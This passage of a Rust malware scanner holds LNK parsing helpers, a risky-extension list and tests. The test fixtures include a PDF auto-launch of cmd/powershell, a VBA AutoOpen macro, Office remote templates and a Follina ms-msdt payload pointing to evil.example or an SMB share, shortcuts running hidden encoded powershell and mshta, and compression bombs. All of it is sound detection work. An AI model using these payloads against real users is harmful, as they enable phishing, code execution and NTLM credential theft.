            if let Some(info_slice) = bytes.get(pos..info_end) {
                append_printable_ascii(info_slice, &mut combined);
            }
            pos = info_end;
        }
    }

    // Parse up to 5 structured StringData blocks: NAME, RELATIVE_PATH, WORKING_DIR, ARGS, ICON.
    const STRING_FLAGS: [u32; 5] = [0x0004, 0x0008, 0x0010, 0x0020, 0x0040];
    for flag in STRING_FLAGS {
        if (link_flags & flag) == 0 {
            continue;
        }
        let Some(char_count) = read_u16_le(bytes, pos) else {
            break;
        };
        pos = pos.saturating_add(2);
        let count = usize::from(char_count);
        if is_unicode {
            let byte_len = count.saturating_mul(2);
            let Some(slice) = bytes.get(pos..pos.saturating_add(byte_len)) else {
                break;
            };
            let utf16: Vec<u16> = slice
                .as_chunks::<2>()
                .0
                .iter()
                .map(|pair| u16::from_le_bytes(*pair))
                .collect();
            combined.push(' ');
            combined.push_str(&String::from_utf16_lossy(&utf16));
            pos = pos.saturating_add(byte_len);
        } else {
            let Some(slice) = bytes.get(pos..pos.saturating_add(count)) else {
                break;
            };
            combined.push(' ');
            combined.push_str(&String::from_utf8_lossy(slice));
            pos = pos.saturating_add(count);
        }
    }

    // Also inspect trailing ExtraData blocks (e.g. EnvironmentVariableDataBlock / DarwinDataBlock).
    if let Some(tail) = bytes.get(pos..) {
        append_printable_ascii(tail, &mut combined);
        append_printable_utf16le(tail, &mut combined);
    }

    combined
}

fn append_printable_ascii(slice: &[u8], out: &mut String) {
    let mut run = Vec::new();
    for &b in slice {
        if (0x20..=0x7E).contains(&b) {
            run.push(b);
        } else {
            if run.len() >= 6 {
                out.push(' ');
                out.push_str(&String::from_utf8_lossy(&run));
            }
            run.clear();
        }
    }
    if run.len() >= 6 {
        out.push(' ');
        out.push_str(&String::from_utf8_lossy(&run));
    }
}

fn append_printable_utf16le(slice: &[u8], out: &mut String) {
    let mut run = Vec::new();
    for pair in slice.as_chunks::<2>().0 {
        let ch = u16::from_le_bytes(*pair);
        if (0x20..=0x7E).contains(&ch) {
            run.push(ch as u8);
        } else {
            if run.len() >= 6 {
                out.push(' ');
                out.push_str(&String::from_utf8_lossy(&run));
            }
            run.clear();
        }
    }
    if run.len() >= 6 {
        out.push(' ');
        out.push_str(&String::from_utf8_lossy(&run));
    }
}

fn contains_remote_unc_executable(lower: &str) -> bool {
    const RISKY_EXTS: &[&str] = &[
        ".exe", ".dll", ".scr", ".vbs", ".vbe", ".js", ".jse", ".hta", ".ps1", ".bat", ".cmd",
        ".msi",
    ];
    for token in lower.split_whitespace() {
        let cleaned = token.trim_matches(|c| matches!(c, '"' | '\'' | '(' | ')' | ',' | ';'));
        if let Some(rest) = cleaned.strip_prefix(r"\\") {
            let mut parts = rest.split('\\');
            let host = parts.next().unwrap_or_default();
            if !host.is_empty()
                && !host.eq_ignore_ascii_case("localhost")
                && host != "127.0.0.1"
                && !host.starts_with('?')
                && RISKY_EXTS.iter().any(|ext| cleaned.ends_with(ext))
            {
                return true;
            }
        }
    }
    false
}

fn read_u16_le(buf: &[u8], offset: usize) -> Option<u16> {
    let slice = buf.get(offset..offset + 2)?;
    Some(u16::from_le_bytes([slice[0], slice[1]]))
}

fn read_u32_le(buf: &[u8], offset: usize) -> Option<u32> {
    let slice = buf.get(offset..offset + 4)?;
    Some(u32::from_le_bytes([slice[0], slice[1], slice[2], slice[3]]))
}

/// Zero-allocation case-insensitive ASCII substring search over raw byte buffers.
fn contains_ascii_ci(haystack: &[u8], needle_lower: &[u8]) -> bool {
    if needle_lower.is_empty() || haystack.len() < needle_lower.len() {
        return false;
    }
    haystack.windows(needle_lower.len()).any(|win| {
        win.iter()
            .zip(needle_lower.iter())
            .all(|(&a, &b)| a.to_ascii_lowercase() == b)
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn build_minimal_iso(filename: &str, payload: &[u8]) -> Vec<u8> {
        // Sectors: 0..16 zero, 16 PVD, 17 root dir, 18 file data
        let mut img = vec![0u8; 20 * ISO_SECTOR_SIZE];

        // Primary Volume Descriptor at sector 16
        let pvd = ISO_PVD_OFFSET;
        img[pvd] = 1;
        img[pvd + 1..pvd + 6].copy_from_slice(b"CD001");
        img[pvd + 6] = 1;

        // Root directory record at PVD + 156 pointing to sector 17
        let root_rec = pvd + 156;
        img[root_rec] = 34;
        img[root_rec + 2..root_rec + 6].copy_from_slice(&17u32.to_le_bytes());
        img[root_rec + 10..root_rec + 14].copy_from_slice(&(ISO_SECTOR_SIZE as u32).to_le_bytes());
        img[root_rec + 25] = 0x02; // directory
        img[root_rec + 32] = 1;
        img[root_rec + 33] = 0;

        // File directory entry at sector 17 pointing to sector 18
        let dir = 17 * ISO_SECTOR_SIZE;
        let name_bytes = filename.as_bytes();
        let rec_len = 33 + name_bytes.len() + usize::from(name_bytes.len().is_multiple_of(2));
        img[dir] = rec_len as u8;
        img[dir + 2..dir + 6].copy_from_slice(&18u32.to_le_bytes());
        img[dir + 10..dir + 14].copy_from_slice(&(payload.len() as u32).to_le_bytes());
        img[dir + 25] = 0x00; // regular file
        img[dir + 32] = name_bytes.len() as u8;
        img[dir + 33..dir + 33 + name_bytes.len()].copy_from_slice(name_bytes);

        // File payload at sector 18
        let data = 18 * ISO_SECTOR_SIZE;
        img[data..data + payload.len()].copy_from_slice(payload);
        img
    }

    #[test]
    fn pdf_analyzer_catches_auto_launch_and_ignores_benign_pdf() {
        let benign = b"%PDF-1.7\n1 0 obj<< /Type /Catalog /Pages 2 0 R >>endobj\n%%EOF";
        assert!(inspect_pdf_bytes(benign).is_none());

        // Benign PDF containing URL paths like `/aa/` and `/js/` must not false-positive.
        let benign_urls = b"%PDF-1.7\n(https://example.com/aa/page) (https://example.com/js/app.launchurl/help)\n%%EOF";
        assert!(inspect_pdf_bytes(benign_urls).is_none());

        let malicious = b"%PDF-1.7\n<< /OpenAction << /S /Launch /Win << /F (cmd.exe) /P (/c powershell) >> >> >>";
        let verdict = inspect_pdf_bytes(malicious).expect("malicious PDF detected");
        assert!(matches!(verdict, ScanVerdict::Malicious { .. }));
    }

    #[test]
    fn ole2_and_ooxml_analyzers_catch_autoexec_macro_and_remote_template() {
        let mut benign_ole = OLE2_MAGIC.to_vec();
        benign_ole.extend_from_slice(b"Quarterly Budget Report 2026");
        assert!(inspect_ole2_macro_bytes(&benign_ole).is_none());

        let mut mal_ole = OLE2_MAGIC.to_vec();
        mal_ole.extend_from_slice(b"_VBA_PROJECT\0Sub AutoOpen()\nCreateObject(\"WScript.Shell\").Run \"powershell\"\nEnd Sub");
        assert!(matches!(
            inspect_ole2_macro_bytes(&mal_ole),
            Some(ScanVerdict::Malicious { .. })
        ));

        // Real phishing remote template -> Malicious.
        let rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/></Relationships>"#;
        assert!(matches!(
            inspect_ooxml_member("word/_rels/document.xml.rels", rels),
            Some(ScanVerdict::Malicious { .. })
        ));

        // Real Follina ms-msdt -> Malicious.
        let follina = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="mhtml:http://evil.example/a.html!x-usc:ms-msdt:/id PCWDiagnostic" TargetMode="External"/></Relationships>"#;
        assert!(matches!(
            inspect_ooxml_member("word/_rels/document.xml.rels", follina),
            Some(ScanVerdict::Malicious { .. })
        ));

        // Real SMB remote template (NTLM theft) -> Malicious.
        let smb_rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="file://attacker.example/share/evil.dotm" TargetMode="External"/></Relationships>"#;
        assert!(matches!(
            inspect_ooxml_member("word/_rels/settings.xml.rels", smb_rels),
            Some(ScanVerdict::Malicious { .. })
        ));

        // Regression (v1.11.1): Legitimate Microsoft Word local template (`file:///C:\...\Normal.dotm`) -> Clean!
        let local_tpl = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="file:///C:\Users\Teacher\AppData\Roaming\Microsoft\Templates\Normal.dotm" TargetMode="External"/></Relationships>"#;
        assert!(inspect_ooxml_member("word/_rels/settings.xml.rels", local_tpl).is_none());

        // Regression (v1.11.1): Legitimate Office template mixing an external https hyperlink with a separate internal oleObject -> Clean!
        let mixed_rels = br#"<Relationships>
            <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/docs" TargetMode="External"/>
            <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/oleObject1.bin"/>
        </Relationships>"#;
        assert!(inspect_ooxml_member("word/_rels/document.xml.rels", mixed_rels).is_none());

        // Regression (v1.11.1): Official Microsoft Office template gallery URL -> Clean!
        let ms_tpl = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://templates.office.com/en-us/resume.dotx" TargetMode="External"/></Relationships>"#;
        assert!(inspect_ooxml_member("word/_rels/settings.xml.rels", ms_tpl).is_none());
    }

    #[test]
    fn iso9660_extractor_reads_embedded_lure_file_zero_copy() {
        let payload = b"INVOICE_LURE_PAYLOAD_12345";
        let iso = build_minimal_iso("INVOICE.LNK;1", payload);
        assert!(is_iso9660_magic(&iso));

        let mut extracted: Vec<(String, Vec<u8>)> = Vec::new();
        inspect_iso9660_bytes(
            &iso,
            "invoice.iso",
            &ArchiveLimits::default(),
            |name, data| {
                extracted.push((name.to_string(), data.to_vec()));
                Ok(ArchiveTraversalAction::Continue)
            },
        )
        .expect("iso inspect");

        assert_eq!(extracted.len(), 1);
        assert_eq!(extracted[0].0, "invoice.iso!INVOICE.LNK");
        assert_eq!(extracted[0].1, payload);
    }

    #[test]
    fn tar_extractor_inspects_regular_files_cleanly() {
        let mut tar_buf = Vec::new();
        {
            let mut builder = tar::Builder::new(&mut tar_buf);
            let data = b"hello tar payload";
            let mut header = tar::Header::new_gnu();
            header.set_size(data.len() as u64);
            header.set_mode(0o644);
            header.set_cksum();
            builder
                .append_data(&mut header, "nested/sample.txt", &data[..])
                .expect("append");
            builder.finish().expect("finish");
        }
        assert!(is_tar_magic(&tar_buf));

        let mut seen = Vec::new();
        inspect_tar_bytes(
            &tar_buf,
            "pkg.tar",
            &ArchiveLimits::default(),
            |name, data| {
                seen.push((name.to_string(), data.to_vec()));
                Ok(ArchiveTraversalAction::Continue)
            },
        )
        .expect("tar inspect");

        assert_eq!(seen.len(), 1);
        assert_eq!(seen[0].0, "pkg.tar!nested/sample.txt");
        assert_eq!(seen[0].1, b"hello tar payload");
    }

    #[test]
    fn gzip_inspector_unpacks_tar_gz_and_blocks_gzip_bomb() {
        use std::io::Write;

        let mut tar_buf = Vec::new();
        {
            let mut builder = tar::Builder::new(&mut tar_buf);
            let data = b"nested tgz lure";
            let mut header = tar::Header::new_gnu();
            header.set_size(data.len() as u64);
            header.set_mode(0o644);
            header.set_cksum();
            builder
                .append_data(&mut header, "drop/run.vbs", &data[..])
                .expect("append");
            builder.finish().expect("finish");
        }
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
        enc.write_all(&tar_buf).expect("gz write");
        let tgz = enc.finish().expect("gz finish");
        assert!(is_gzip_magic(&tgz));

        let mut seen = Vec::new();
        inspect_gzip_bytes(
            &tgz,
            "invoice.tar.gz",
            &ArchiveLimits::default(),
            |name, data| {
                seen.push((name.to_string(), data.to_vec()));
                Ok(ArchiveTraversalAction::Continue)
            },
        )
        .expect("tgz inspect");
        assert_eq!(seen.len(), 1);
        assert_eq!(seen[0].0, "invoice.tar.gz!drop/run.vbs");
        assert_eq!(seen[0].1, b"nested tgz lure");

        // High-ratio gzip bomb (12 MiB of zeroes exceeds the 10 MiB ratio-check threshold
        // and compresses to ~12 KiB -> ~1000x ratio > 100x limit).
        let mut bomb_enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::best());
        bomb_enc
            .write_all(&vec![0u8; 12 * 1024 * 1024])
            .expect("bomb write");
        let bomb = bomb_enc.finish().expect("bomb finish");
        let err = inspect_gzip_bytes(&bomb, "bomb.gz", &ArchiveLimits::default(), |_, _| {
            Ok(ArchiveTraversalAction::Continue)
        })
        .expect_err("gzip bomb must be rejected");
        assert!(matches!(err, S8Error::ArchiveBombDetected { .. }));
    }

    fn build_minimal_lnk(args: &str) -> Vec<u8> {
        let mut buf = vec![0u8; 76];
        buf[0..8].copy_from_slice(&LNK_MAGIC);
        // LinkFlags: HasArguments (0x20) | IsUnicode (0x80)
        buf[20..24].copy_from_slice(&0x0000_00A0u32.to_le_bytes());
        let utf16: Vec<u16> = args.encode_utf16().collect();
        buf.extend_from_slice(&(utf16.len() as u16).to_le_bytes());
        for unit in utf16 {
            buf.extend_from_slice(&unit.to_le_bytes());
        }
        buf
    }

    #[test]
    fn lnk_analyzer_catches_weaponized_shortcuts_and_ignores_benign_ones() {
        let benign = build_minimal_lnk(r"C:\Users\alice\Documents\notes.txt");
        assert!(is_lnk_magic(&benign));
        assert!(inspect_lnk_bytes(&benign).is_none());

        let evil_ps = build_minimal_lnk("powershell.exe -w hidden -enc SQBFAFgA");
        assert!(matches!(
            inspect_lnk_bytes(&evil_ps),
            Some(ScanVerdict::Malicious { .. })
        ));

        let evil_mshta = build_minimal_lnk("mshta.exe https://evil.example/invoice.hta");
        assert!(matches!(
            inspect_lnk_bytes(&evil_mshta),
            Some(ScanVerdict::Malicious { .. })
        ));

        let unc_lure = build_minimal_lnk(r"\\198.51.100.42\share\invoice.exe");
        assert!(matches!(
            inspect_lnk_bytes(&unc_lure),
            Some(ScanVerdict::Suspicious { .. })
        ));
    }

    #[test]
    fn sevenz_inspector_unpacks_members_and_blocks_7z_bomb() {
        let mut sz_buf = Vec::new();
        {
            let mut writer =
                sevenz_rust2::ArchiveWriter::new(Cursor::new(&mut sz_buf)).expect("7z writer");
            let mut entry = sevenz_rust2::ArchiveEntry::new_file("lure/doc.vbs");
            let payload = b"WScript.Echo \"7z test\"";
            entry.size = payload.len() as u64;
            writer
                .push_archive_entry(entry, Some(Cursor::new(payload)))
                .expect("push 7z entry");
            writer.finish().expect("finish 7z");
        }
        assert!(is_7z_magic(&sz_buf));

        let mut seen = Vec::new();
        inspect_7z_bytes(
            &sz_buf,
            "invoice.7z",
            &ArchiveLimits::default(),
            |name, data| {
                seen.push((name.to_string(), data.to_vec()));
                Ok(ArchiveTraversalAction::Continue)
            },
        )
        .expect("7z inspect");
        assert_eq!(seen.len(), 1);
        assert_eq!(seen[0].0, "invoice.7z!lure/doc.vbs");
        assert_eq!(seen[0].1, b"WScript.Echo \"7z test\"");

        // 12 MiB of zeroes compresses tightly inside 7z -> exceeds 10 MiB / 100:1 bomb ratio
        let mut bomb_buf = Vec::new();
        {
            let mut writer =
                sevenz_rust2::ArchiveWriter::new(Cursor::new(&mut bomb_buf)).expect("7z bomb");
            let zeroes = vec![0u8; 12 * 1024 * 1024];
            let mut entry = sevenz_rust2::ArchiveEntry::new_file("zero.bin");
            entry.size = zeroes.len() as u64;
            writer
                .push_archive_entry(entry, Some(Cursor::new(zeroes)))
                .expect("push bomb");
            writer.finish().expect("finish bomb");
        }
        let err = inspect_7z_bytes(&bomb_buf, "bomb.7z", &ArchiveLimits::default(), |_, _| {
            Ok(ArchiveTraversalAction::Continue)
        })
        .expect_err("7z bomb must be rejected");
        assert!(matches!(err, S8Error::ArchiveBombDetected { .. }));
    }
}
